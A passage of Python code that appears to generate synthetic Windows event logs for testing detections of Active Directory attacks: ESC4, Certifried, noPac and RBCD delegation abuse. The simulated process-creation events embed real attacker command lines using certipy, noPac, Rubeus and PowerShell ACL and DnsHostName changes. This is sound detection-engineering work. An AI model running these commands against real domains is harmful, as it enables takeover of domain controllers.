    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_esc4_template_modification(config, session_context):
    """Suspicious certificate template modification — AD CS ESC4.

    ESC4 is the "own the template" step of the AD CS attack path: instead of
    finding a template that already allows enrollee-supplied subjects (ESC1), the
    attacker rewrites a template's ACL so a principal they control can edit it,
    then arms ESC1 on it and enrolls. It is a *directory write* to
    CN=<template>,CN=Certificate Templates,CN=Public Key Services,... which makes
    it visible in two places at once:

      - the DC records the directory-service access (4662) and the attribute
        change (5136 nTSecurityDescriptor delete+add, then
        msPKI-Certificate-Name-Flag);
      - the CA records the template change itself (4899 content, 4900 security).

    XSIAM's event-collection reference names **4899, 4900 and 4662** for
    "Suspicious certificate template modification"; 5136 is not in that list.
    The generator emits all four shapes so the analytic can key on whichever it
    actually reads, and so the 5136 leg still tells the directory-service story.

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4688 certipy template -write-default-configuration
      3. 4899 the CA sees the template content change
      4. 4900 the CA sees the template security descriptor change
      5. 4662 read / WRITE_DAC / property writes on the template object
      6. 5136 nTSecurityDescriptor delete+add, then msPKI-Certificate-Name-Flag
      7. 4689 process exit

    STATUS (2026-11-17): WIP. Three deliveries, zero alerts:

      attempt 1 14:28Z  5136 only (SDDL delete+add granting Authenticated Users
                        full control, plus name-flag = 1)
      attempt 2 14:40Z  + the 4662 legs (0x10 read, 0x40000 WRITE_DAC %%1539,
                        0x20 property write %%7685 for nTSecurityDescriptor and
                        msPKI-Certificate-Name-Flag)
      attempt 3 14:49Z  + 4899 and 4900 from the CA (old/new content and old/new
                        security descriptor)

    All three verified ingested with DN, class, attributes and SDDLs intact.
    What remains unverified is the 4899/4900 EventData naming: Microsoft
    publishes no per-event page for either, so they follow the published message
    template plus 4898's field names. Do not tune this further without a captured
    real 4899/4900 to compare against — the same wall as 4898.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    dc_host = _get_dc_hostname(config)
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))
    template = random.choice(_CERT_TEMPLATES_VULNERABLE)
    template_dn = (f"CN={template},CN=Certificate Templates,CN=Public Key Services,"
                   f"CN=Services,CN=Configuration,{base_dn}")
    template_guid = "{" + str(uuid.uuid4()) + "}"
    template_oid = (f"1.3.6.1.4.1.311.21.8.{random.randint(1000000, 9999999)}."
                    f"{random.randint(1000000, 9999999)}")

    # Before: subject is built from AD (0x0). After: enrollee supplies subject
    # (0x1) — the ESC1 condition the new ACL lets the attacker set. Both sides use
    # the CA's captured text-dump format (the same renderer 4898 uses), because a
    # real 4899/4900 old/new block is that dump with the flag flipped.
    old_content = _ca_template_content(template, enrollee_supplies_subject=False,
                                       schema_version="2")
    new_content = _ca_template_content(template, enrollee_supplies_subject=True,
                                       schema_version="2")

    # Captured-style SDDL + ACE table. The ESC4 delta is the same full-control ACE
    # DA/EA hold, granted to Authenticated Users.
    old_sd = _ca_template_security_descriptor(
        config, enrollee_supplies_subject=False,
        authenticated_users_full_control=False)
    new_sd = _ca_template_security_descriptor(
        config, enrollee_supplies_subject=False,
        authenticated_users_full_control=True)

    events = []
    t = time.time()
    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(3.0, 9.0)

    tool = random.choice([
        ("C:\\Users\\Public\\certipy.exe",
         f'certipy template -u {u["username"]}@{dns_domain} -p <redacted> '
         f'-dc-ip {dc_host} -template {template} -write-default-configuration '
         f'-save-old'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "$acl = Get-Acl '
         f"'AD:\\CN={template},CN=Certificate Templates,CN=Public Key Services,"
         f"CN=Services,CN=Configuration,{base_dn}'; $acl.AddAccessRule("
         f"(New-Object System.DirectoryServices.ActiveDirectoryAccessRule("
         f"'\"Authenticated Users\",'GenericAll','Allow'))); Set-Acl -Path "
         f"'AD:\\CN={template},CN=Certificate Templates,CN=Public Key Services,"
         f"CN=Services,CN=Configuration,{base_dn}' -AclObject $acl\""),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 2.0)

    # The CA sees the change first: it holds the template definitions.
    events.append(json.dumps(_build_4899(
        u, config, template_name=template, old_content=old_content,
        new_content=new_content, template_oid=template_oid, ts=t)))
    t += random.uniform(0.3, 1.0)
    events.append(json.dumps(_build_4900(
        u, config, template_name=template, old_content=old_content,
        new_content=new_content, old_security_descriptor=old_sd,
        new_security_descriptor=new_sd, template_oid=template_oid, ts=t)))
    t += random.uniform(0.3, 1.0)

    # Directory-service access records: read the ACL, take WRITE_DAC, write the two
    # attributes. ObjectType is the template class schemaIdGuid (e5209ca2-...), and
    # the property GUIDs are the attributes' own schema IDs — the same construction
    # that makes the DCSync and AdminSDHolder 4662 legs resolve.
    events.append(json.dumps(_build_4662(
        u, config,
        object_type=f"%{_GUID_CLASS_PKI_TEMPLATE}",
        object_name=template_dn,
        access_mask="0x10",
        properties=f"%%7684\n    {_GUID_CLASS_PKI_TEMPLATE}\n",
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.2, 0.5)
    events.append(json.dumps(_build_4662(
        u, config,
        object_type=f"%{_GUID_CLASS_PKI_TEMPLATE}",
        object_name=template_dn,
        access_mask="0x40000",
        properties=f"%%1539\n    {_GUID_CLASS_PKI_TEMPLATE}\n",
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.1, 0.3)
    events.append(json.dumps(_build_4662(
        u, config,
        object_type=f"%{_GUID_CLASS_PKI_TEMPLATE}",
        object_name=template_dn,
        access_mask="0x20",
        properties=(f"%%7685\n    {_GUID_CLASS_PKI_TEMPLATE}\n    "
                    f"{_GUID_ATTR_NTSECURITYDESCRIPTOR}\n"),
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.1, 0.3)
    events.append(json.dumps(_build_4662(
        u, config,
        object_type=f"%{_GUID_CLASS_PKI_TEMPLATE}",
        object_name=template_dn,
        access_mask="0x20",
        properties=(f"%%7685\n    {_GUID_CLASS_PKI_TEMPLATE}\n    "
                    f"{_GUID_ATTR_MS_PKI_NAME_FLAG}\n"),
        operation_type="Object Access",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.3, 0.8)

    # The DC's own record: value deleted then value added, then the flag write.
    events.append(json.dumps(_build_5136(
        u, config, object_dn=template_dn,
        object_class="pKICertificateTemplate",
        object_guid=template_guid,
        attribute_name="nTSecurityDescriptor",
        attribute_value=old_sd,
        attribute_syntax_oid="2.5.5.15",
        operation_type="%%14675",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.02, 0.1)
    events.append(json.dumps(_build_5136(
        u, config, object_dn=template_dn,
        object_class="pKICertificateTemplate",
        object_guid=template_guid,
        attribute_name="nTSecurityDescriptor",
        attribute_value=new_sd,
        attribute_syntax_oid="2.5.5.15",
        operation_type="%%14674",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.02, 0.1)
    events.append(json.dumps(_build_5136(
        u, config, object_dn=template_dn,
        object_class="pKICertificateTemplate",
        object_guid=template_guid,
        attribute_name="msPKI-Certificate-Name-Flag",
        attribute_value="1",
        attribute_syntax_oid="2.5.5.9",
        operation_type="%%14674",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_dnshostname_spoofing(config, session_context):
    """Suspicious dNSHostName attribute change to a DC name — CVE-2022-26923
    (Certifried) and related privilege escalation attacks.

    The attacker modifies the dNSHostName attribute of a machine account they
    control to match a domain controller's name.  When AD CS processes a
    certificate request from this machine, it issues a cert with the DC's
    identity, allowing the attacker to authenticate as the DC and perform
    DCSync.

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4741 or pre-existing machine account (attacker may create a new one)
      3. 4688 PowerShell / Certify process creation
      4. 5136 dNSHostName modified to the DC's FQDN
      5. 5136 servicePrincipalName updated to match DC SPNs
      6. 4742 carrying the new DnsHostName — this is the event the detector reads
      7. 4769 TGS request using the spoofed identity
      8. 4689 process exit

    Detection keys (verified against the tenant on 2026-11-18, alerts 803275 /
    803276 / 803488):
      - the **4742** state-carrying event, with `DnsHostName` set to the FQDN of
        a domain controller the identity graph actually knows. A 5136 pair on
        its own does not fire, and a synthetic DC-looking name
        (`DC01.examplecorp.local`) never matches.
      - the value has to name a real DC asset, which is why the spoof target
        comes from `_get_spoof_dc_fqdn()` rather than `_get_dc_hostname()`.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    spoof_dc = _get_spoof_dc_fqdn(config)

    dns_domain = _get_dns_domain(config)
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)

    machine_suffix = random.randint(100, 9999)
    machine_name = random.choice(["YOURPC", "WKSTMP", "DESKTOP", "CLIENT"]) + str(machine_suffix)
    machine_sam = f"{machine_name}$"
    machine_dn = f"CN={machine_name},CN=Computers,{base_dn}"
    machine_guid = "{" + str(uuid.uuid4()) + "}"
    machine_sid = _stable_user_sid(machine_name)

    events = []
    t = time.time()

    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    create_machine = random.random() < 0.5
    if create_machine:
        events.append(json.dumps(_build_4741(u, config,
                                             target_computer_name=machine_sam,
                                             target_sid=machine_sid,
                                             sam_account_name=machine_sam,
                                             dns_host_name=f"{machine_name.lower()}.{dns_domain}",
                                             spns=f"HOST/{machine_name.lower()}.{dns_domain} "
                                                  f"RestrictedKrbHost/{machine_name.lower()}.{dns_domain}",
                                             new_uac_value="0x1000",
                                             logon_id=logon_id, ts=t)))
        t += random.uniform(0.5, 1.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "Set-ADComputer {machine_name} '
         f"-DnsHostName '{spoof_dc}'\""),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "Get-ADComputer {machine_name} | '
         f"Set-ADComputer -DnsHostName '{spoof_dc}'\""),
        ("C:\\Users\\Public\\Certipy.exe",
         f"Certipy.exe account update -u {u['username']}@{dns_domain} "
         f"-p <password> -user {machine_name}$ -dns {spoof_dc}"),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    old_dns = f"{machine_name.lower()}.{dns_domain}"
    old_spn_host = f"HOST/{old_dns}"
    old_spn_rkrb = f"RestrictedKrbHost/{old_dns}"
    new_spn_host = f"HOST/{spoof_dc}"
    new_spn_rkrb = f"RestrictedKrbHost/{spoof_dc}"

    # 5136 pair: dNSHostName Value Deleted (old) then Value Added (new)
    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=machine_dn,
        object_class="computer",
        object_guid=machine_guid,
        attribute_name="dNSHostName",
        attribute_value=old_dns,
        attribute_syntax_oid="2.5.5.12",
        operation_type="%%14675",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += 0.001
    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=machine_dn,
        object_class="computer",
        object_guid=machine_guid,
        attribute_name="dNSHostName",
        attribute_value=spoof_dc,
        attribute_syntax_oid="2.5.5.12",
        operation_type="%%14674",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += 0.001

    # 5136 pairs: servicePrincipalName delete old, add new (per SPN)
    for old_spn, new_spn in [(old_spn_host, new_spn_host),
                              (old_spn_rkrb, new_spn_rkrb)]:
        events.append(json.dumps(_build_5136(
            u, config,
            object_dn=machine_dn,
            object_class="computer",
            object_guid=machine_guid,
            attribute_name="servicePrincipalName",
            attribute_value=old_spn,
            attribute_syntax_oid="2.5.5.12",
            operation_type="%%14675",
            op_correlation_id=op_corr_id,
            logon_id=logon_id, ts=t)))
        t += 0.001
        events.append(json.dumps(_build_5136(
            u, config,
            object_dn=machine_dn,
            object_class="computer",
            object_guid=machine_guid,
            attribute_name="servicePrincipalName",
            attribute_value=new_spn,
            attribute_syntax_oid="2.5.5.12",
            operation_type="%%14674",
            op_correlation_id=op_corr_id,
            logon_id=logon_id, ts=t)))
        t += 0.001
    t += 0.01

    # 4742: computer account changed. Only DnsHostName is populated — that is
    # exactly the shape the tenant's real 4742 uses for unchanged attributes
    # ("-"), and it is the event the dNSHostName analytics read.
    events.append(json.dumps(_build_4742(
        u, config,
        target_computer_name=machine_sam,
        target_sid=machine_sid,
        sam_account_name="-",
        dns_host_name=spoof_dc,
        spns="-",
        logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 3.0)

    fake_machine_user = {**u, "username": machine_sam, "hostname": spoof_dc}
    events.append(json.dumps(_build_4769(fake_machine_user, config,
                                         service_spn=f"ldap/{spoof_dc}",
                                         encryption="0x12",
                                         ip_override=u.get("ip"),
                                         ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_samaccountname_spoofing(config, session_context):
    """TGT request with a spoofed sAMAccountName — CVE-2021-42278/42287 (noPac).

    The attacker creates a machine account, renames its sAMAccountName to match
    a domain controller (without the trailing $), requests a TGT under that
    spoofed name, renames back to avoid collision, then exchanges the TGT for
    a TGS — the KDC resolves the TGT's principal to the real DC account and
    issues a DC-level service ticket.

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4741 machine account created (attacker-controlled)
      3. 4688 PowerShell / noPac tool process creation
      4. 5136 sAMAccountName changed to DC name (e.g., "DC01") — KEY TRIGGER
      5. 4768 TGT request under the spoofed sAMAccountName
      6. 5136 sAMAccountName changed back to original
      7. 4769 TGS request using the spoofed TGT → DC service ticket
      8. 4689 process exit

    Detection keys:
      - 5136 with AttributeLDAPDisplayName=sAMAccountName and value matching
        a domain controller name (without trailing $)
      - 5136 servicePrincipalName cleared (triggers "SPNs cleared from a machine account")
      - 4768 for a principal that matches a DC name
      - sAMAccountName rename events (5136) bracketing a 4768
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)
    domain = _get_domain(config)
    dc_host = _get_dc_hostname(config)
    dc_short = _get_dc_short(config)
    dc_parts = dns_domain.split(".")
    base_dn = ",".join(f"DC={p}" for p in dc_parts)

    machine_suffix = random.randint(100, 9999)
    machine_name = random.choice(["YOURPC", "WKSTMP", "DESKTOP", "CLIENT"]) + str(machine_suffix)
    machine_sam = f"{machine_name}$"
    machine_dn = f"CN={machine_name},CN=Computers,{base_dn}"
    machine_guid = "{" + str(uuid.uuid4()) + "}"
    machine_sid = _stable_user_sid(machine_name)

    events = []
    t = time.time()

    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    original_spns = [
        f"HOST/{machine_name.lower()}.{dns_domain}",
        f"RestrictedKrbHost/{machine_name.lower()}.{dns_domain}",
    ]
    events.append(json.dumps(_build_4741(u, config,
                                         target_computer_name=machine_sam,
                                         target_sid=machine_sid,
                                         sam_account_name=machine_sam,
                                         dns_host_name=f"{machine_name.lower()}.{dns_domain}",
                                         spns=" ".join(original_spns),
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -ep bypass -c "Set-ADComputer {machine_name} '
         f"-ServicePrincipalName @{{}} ; Set-ADComputer {machine_name} "
         f"-SamAccountName '{dc_short}'\""),
        ("C:\\Users\\Public\\noPac.exe",
         f"noPac.exe -domain {dns_domain} -user {u['username']} -pass <password> "
         f"-dc-ip {dc_host} -impersonate Administrator"),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    for spn in original_spns:
        events.append(json.dumps(_build_5136(
            u, config,
            object_dn=machine_dn,
            object_class="computer",
            object_guid=machine_guid,
            attribute_name="servicePrincipalName",
            attribute_value=spn,
            attribute_syntax_oid="2.5.5.12",
            operation_type="%%14675",
            op_correlation_id=op_corr_id,
            logon_id=logon_id, ts=t)))
        t += 0.001

    t += random.uniform(0.3, 0.8)

    events.append(json.dumps(_build_4742(
        u, config,
        target_computer_name=machine_sam,
        target_sid=machine_sid,
        sam_account_name=machine_sam,
        dns_host_name=f"{machine_name.lower()}.{dns_domain}",
        spns="-",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.2, 0.5)

    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=machine_dn,
        object_class="computer",
        object_guid=machine_guid,
        attribute_name="sAMAccountName",
        attribute_value=machine_sam,
        attribute_syntax_oid="2.5.5.12",
        operation_type="%%14675",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += 0.001
    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=machine_dn,
        object_class="computer",
        object_guid=machine_guid,
        attribute_name="sAMAccountName",
        attribute_value=dc_short,
        attribute_syntax_oid="2.5.5.12",
        operation_type="%%14674",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += 0.05

    # 4742 carrying the SPOOFED name — this is the event the detector can actually read.
    # The rename to a DC name was previously expressed only in the 5136 pair above, and
    # 5136 is NOT in XSIAM's analytics intake, so "this machine account name was modified
    # to <DC name>" was invisible: the single 4742 emitted earlier still reported the
    # ORIGINAL name, so "TGT request with a spoofed sAMAccountName - Event log"
    # (rule aa13b505) never saw the rename on a consumed event.
    events.append(json.dumps(_build_4742(
        u, config,
        target_computer_name=machine_sam,
        target_sid=machine_sid,
        sam_account_name=dc_short,
        dns_host_name=f"{machine_name.lower()}.{dns_domain}",
        spns="-",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.3, 0.8)

    # The 4768 must name the spoofed account WITH its trailing "$".
    #
    # This is not theory — it is what the events that actually fired "TGT request with a
    # spoofed sAMAccountName - Event log" (rule aa13b505) contained. The last such event
    # still in retention, 2026-07-02 08:39, carries TargetUserName="DC01$". The rule then
    # stopped firing entirely, and the current generator emits "DC01" with no "$".
    #
    # (Conceptually noPac renames the machine account to the DC name *without* the "$";
    # the KDC still logs the principal with it. Match the observed event, not the theory.)
    #
    # The 4769 below deliberately keeps the bare "DC01" form: that shape currently fires
    # "Service ticket request with a spoofed sAMAccountName" (rule 633ca673) reliably, and
    # is not to be disturbed while fixing its sibling.
    # IpAddress "::1" — the request appears to originate ON the DC, which is what the
    # alert text describes ("requested from host DC01.examplecorp.local"). This is the one
    # SYSTEMATIC difference between the events that fired rule aa13b505 on 2026-07-02 and
    # the ones that stopped firing: the July events carried ::1, the current generator
    # always emits the acting user's routable IP. (TicketEncryptionType also differed,
    # 0x11 vs 0x12, but that is random from _TICKET_ENC_NORMAL and therefore noise.)
    spoofed_tgt_user = {**u, "username": f"{dc_short}$", "hostname": dc_host, "ip": "::1"}
    spoofed_user = {**u, "username": dc_short, "hostname": dc_host}
    events.append(json.dumps(_build_4768(spoofed_tgt_user, config, ip_override="::1",
                                         ts=t)))
    t += random.uniform(0.2, 0.5)

    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=machine_dn,
        object_class="computer",
        object_guid=machine_guid,
        attribute_name="sAMAccountName",
        attribute_value=dc_short,
        attribute_syntax_oid="2.5.5.12",
        operation_type="%%14675",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += 0.001
    events.append(json.dumps(_build_5136(
        u, config,
        object_dn=machine_dn,
        object_class="computer",
        object_guid=machine_guid,
        attribute_name="sAMAccountName",
        attribute_value=machine_sam,
        attribute_syntax_oid="2.5.5.12",
        operation_type="%%14674",
        op_correlation_id=op_corr_id,
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4769(spoofed_user, config,
                                         service_spn=f"cifs/{dc_host}",
                                         encryption="0x12",
                                         ip_override=u.get("ip"),
                                         ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


# Delegation SPNs organized by severity for the three XSIAM variants:
#   - Generic service delegation (base severity)
#   - Delegation to a DC service (higher severity)
#   - Delegation to KRBTGT (highest severity — enables golden ticket forgery)
_DELEGATION_TARGETS_GENERIC = [
    "cifs/fs01.{dns_domain}",
    "HTTP/intranet.{dns_domain}",
    "MSSQLSvc/sql01.{dns_domain}:1433",
    "WSMAN/mgmt01.{dns_domain}",
    "HTTP/sharepoint.{dns_domain}",
]

_DELEGATION_TARGETS_DC = [
    "ldap/{dc_host}",
    "cifs/{dc_host}",
    "HOST/{dc_host}",
    "GC/{dc_host}/{dns_domain}",
]

_DELEGATION_TARGETS_KRBTGT = [
    "krbtgt/{dns_domain_upper}",
    "krbtgt",
]


def _patched(rec, **fields):
    """Copy of a built record with EventData fields replaced and the message rebuilt."""
    ed = dict(rec["event_data"]); ed.update(fields)
    out = dict(rec); out["event_data"] = ed
    out["message"] = _format_message(int(rec["event_id"]), ed)
    return out


def _rbcd_s4u_chain(config, actor, *, target_short, writer, writer_sid, attacker_ip,
                    logon_id, t):
    """Resource-based constrained delegation from a brand-new machine account.

    The KrbRelayUp / PowerMad + Rubeus s4u / impacket addcomputer + rbcd + getST
    sequence, field values from Splunk attack_data (krbrelayup, samaccountname_spoofing)
    and the swolfsec / artefacts.help RBCD write-ups:

      4741  NEW$ created by `actor` through MachineAccountQuota: NewUacValue 0x80, the
            four HOST / RestrictedKrbHost SPNs, PrivilegeList SeMachineAccountPrivilege
      5136  msDS-AllowedToActOnBehalfOfOtherIdentity written on the TARGET computer by
            `writer` (the relayed TARGET$ in KrbRelayUp, a user with write rights
            otherwise): syntax 2.5.5.15, SDDL granting NEW$ full control
      4768  TGT for NEW$ from the tool: TicketOptions 0x40800010, lowercase supplied realm
      4769  S4U2Self: NEW$ asks for a ticket to itself, TicketOptions 0x40800018
      4769  S4U2Proxy: NEW$ asks for cifs/TARGET, TicketOptions 0x40820010 (constrained
            delegation bit), TransmittedServices NEW$@REALM

    Returns (events, t, new_machine_sam).
    """
    dns = _get_dns_domain(config)
    realm = dns.upper()
    base_dn = _domain_dn(config)
    new_short = random.choice(["DESKTOP-", "PC-", "WIN-"]) + "".join(
        random.choices("ABCDEFGHJKLMNPQRSTUVWXYZ0123456789", k=7))
    new_sam = f"{new_short}$"
    new_sid = _stable_user_sid(new_sam)
    new_fqdn = f"{new_short}.{dns}"
    target_fqdn = _fqdn(target_short, config)
    target_dn = f"CN={target_short},CN=Computers,{base_dn}"
    target_guid = "{" + str(uuid.uuid5(uuid.NAMESPACE_DNS, target_dn)) + "}"
    events = []

    rec = _build_4741(actor, config, target_computer_name=new_sam, target_sid=new_sid,
                      sam_account_name=new_sam, dns_host_name=new_fqdn,
                      spns="\n\t\t" + _machine_default_spns(new_short, new_fqdn),
                      logon_id=logon_id, ts=t)
    events.append(_patched(rec, PrivilegeList="SeMachineAccountPrivilege"))
    t += random.uniform(5.0, 30.0)

    events.append(_build_5136(
        {**writer, "sid": writer_sid}, config, object_dn=target_dn, object_class="computer",
        object_guid=target_guid,
        attribute_name="msDS-AllowedToActOnBehalfOfOtherIdentity",
        attribute_value=f"O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;{new_sid})",
        attribute_syntax_oid="2.5.5.15", operation_type="%%14674",
        op_correlation_id=_new_logon_guid(), logon_id=logon_id, ts=t))
    t += random.uniform(2.0, 20.0)

    new_acct = {"username": new_sam, "ip": attacker_ip}
    events.append(_patched(_build_4768(new_acct, config, ip_override=attacker_ip,
                                       encryption="0x12", ts=t),
                           TargetDomainName=dns, TicketOptions="0x40800010"))
    t += random.uniform(0.1, 0.5)
    events.append(_patched(_build_4769(new_acct, config, encryption="0x12",
                                       ip_override=attacker_ip, ts=t),
                           TargetUserName=f"{new_sam}@{realm}", ServiceName=new_sam,
                           ServiceSid=new_sid, TicketOptions="0x40800018"))
    t += random.uniform(0.1, 0.5)
    events.append(_patched(_build_4769(new_acct, config, service_spn=f"cifs/{target_fqdn}",
                                       encryption="0x12", ip_override=attacker_ip, ts=t),
                           TargetUserName=f"{new_sam}@{realm}",
                           TicketOptions="0x40820010",
                           TransmittedServices=f"{new_sam}@{realm}"))
    t += random.uniform(0.2, 1.0)
    return events, t, new_sam


def _threat_new_machine_delegation(config, session_context):
    """A just-created machine account performs Kerberos delegation (RBCD + S4U).

    Fires "A new machine attempted Kerberos delegation" (Medium, batch analytic).

    Attack: any authenticated user may create up to ten computer objects (the AD default
    ms-DS-MachineAccountQuota = 10), so an ordinary user adds a machine (PowerMad /
    StandIn), writes resource-based constrained delegation for it onto a server they can
    modify, and Rubeus runs S4U2Self + S4U2Proxy as the new machine to get a service
    ticket to that server as Administrator.

    The new machine itself requests the delegated tickets (its own TGT, then S4U2Self
    and S4U2Proxy); setting AllowedToDelegateTo on it (4742) alone is not the attack.

    Sequence (the chain is _rbcd_s4u_chain):
      1. DC 4624 + endpoint 4624 for the user (no 4672: the quota needs no privilege)
      2. 4688 Rubeus s4u naming the new machine
      3. 4741 the new machine, created by the user
      4. 5136 msDS-AllowedToActOnBehalfOfOtherIdentity on the target server
      5. 4768 TGT for the new machine
      6. 4769 S4U2Self, then 4769 S4U2Proxy to the target server
      7. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    events = []
    t = time.time() - random.uniform(60.0, 180.0)
    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    # An ordinary user: MachineAccountQuota needs no privilege, so no 4672 and no
    # elevated token.
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=False, ts=t)))
    t += random.uniform(2.0, 5.0)

    # The attack tool runs from the user's workstation: PowerMad/StandIn add the machine,
    # write RBCD on a server the user can modify, and Rubeus performs the S4U exchange.
    # The chain is built first so the command line names the machine it creates.
    target_short = random.choice(["FS01", "FS02", "SQL01", "APP01"])
    t_tool = t
    chain, t, machine_sam = _rbcd_s4u_chain(
        config, u, target_short=target_short, writer=u,
        writer_sid=_stable_user_sid(u["username"]),
        attacker_ip=u.get("ip") or "-", logon_id=logon_id,
        t=t_tool + random.uniform(0.5, 1.5))
    tool = ("C:\\Users\\Public\\Rubeus.exe",
            f"Rubeus.exe s4u /user:{machine_sam} /rc4:<hash> "
            f"/impersonateuser:Administrator /msdsspn:cifs/{_fqdn(target_short, config)} /ptt")
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t_tool)))
    events.extend(json.dumps(e) for e in chain)

    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_delegation_change(config, session_context):
    """User account delegation change — attacker modifies msDS-AllowedToDelegateTo
    to enable constrained delegation to a target service.

    Three severity variants (weighted randomly):
      - Generic service delegation: allows impersonation to file/web/SQL services
      - DC service delegation: allows impersonation to DC (ldap/cifs/HOST)
      - KRBTGT delegation: allows forging any ticket (golden ticket equivalent)

    Sequence:
      1. Attacker authenticates → DC-side 4624 + endpoint 4624 + 4672
      2. 4688 PowerShell / AD module process creation
      3. 5136 msDS-AllowedToDelegateTo delete/add pair (old="-", new=SPN)
      4. 5136 userAccountControl delete/add pair (old=512, new=16777728)
      5. 4738 user account changed (UAC + delegation)
      6. 4769 TGS request using the delegated service ticket
      7. 4689 process exit

    Detection keys:
      - 5136 with AttributeLDAPDisplayName=msDS-AllowedToDelegateTo
      - Higher severity when delegation target is a DC service or KRBTGT
      - userAccountControl change to include TRUSTED_TO_AUTH_FOR_DELEGATION (0x1000000)
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    dns_domain = _get_dns_domain(config)
